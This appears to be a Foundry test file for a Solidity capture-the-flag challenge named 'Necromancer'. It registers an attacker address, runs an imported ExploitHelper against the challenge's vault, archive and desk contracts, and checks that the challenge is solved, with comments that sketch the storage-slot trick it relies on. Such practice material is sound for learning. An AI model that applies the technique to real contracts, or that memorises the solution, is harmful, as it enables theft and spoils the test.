// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import "challenge/Challenge.sol";
import "../src/Solve.sol";

interface INecromancerChallenge {
    function register() external;
    function solve() external returns (address learner, bool solved, bytes32 hash);
    function isSolved() external view returns (bool);
    function vaultByLearner(address learner) external view returns (address);
    function packedByLearner(address learner) external view returns (address);
    function archiveByLearner(address learner) external view returns (address);
    function deskByLearner(address learner) external view returns (address);
}

contract SolveTest is Test {
    INecromancerChallenge internal challenge;
    address internal attacker;

    function setUp() public {
        // ── Deploy challenge locally ──────────────────────────────────────────
        challenge = INecromancerChallenge(address(new Challenge()));
        attacker = makeAddr("attacker");
        vm.deal(attacker, 1 ether);
    }

    function testExploit() public {
        // ── Step 1: Register as challenger ────────────────────────────────────
        // attacker EOA is tx.origin; challenge.register() sets challenger = tx.origin
        vm.startPrank(attacker, attacker);

        challenge.register();

        // ── Step 2: Get deployed component addresses ──────────────────────────
        address vault   = challenge.vaultByLearner(attacker);
        address packed  = challenge.packedByLearner(attacker);
        address archive = challenge.archiveByLearner(attacker);
        address desk    = challenge.deskByLearner(attacker);

        // ── Step 3: Deploy helper contract and run the full pipeline ──────────
        // ExploitHelper is msg.sender to all component calls; attacker is tx.origin.
        // syncDesk's sstore(6, caller()) sets _activeOperator = helper address,
        // making it equal to bridgeActor and satisfying closureNote's invariants.
        ExploitHelper helper = new ExploitHelper(vault, packed, archive, desk);
        helper.run();

        // ── Step 4: Trigger solve ─────────────────────────────────────────────
        challenge.solve();

        vm.stopPrank();

        // ── Step 5: Verify ────────────────────────────────────────────────────
        assertTrue(challenge.isSolved(), "challenge not solved");
    }
}
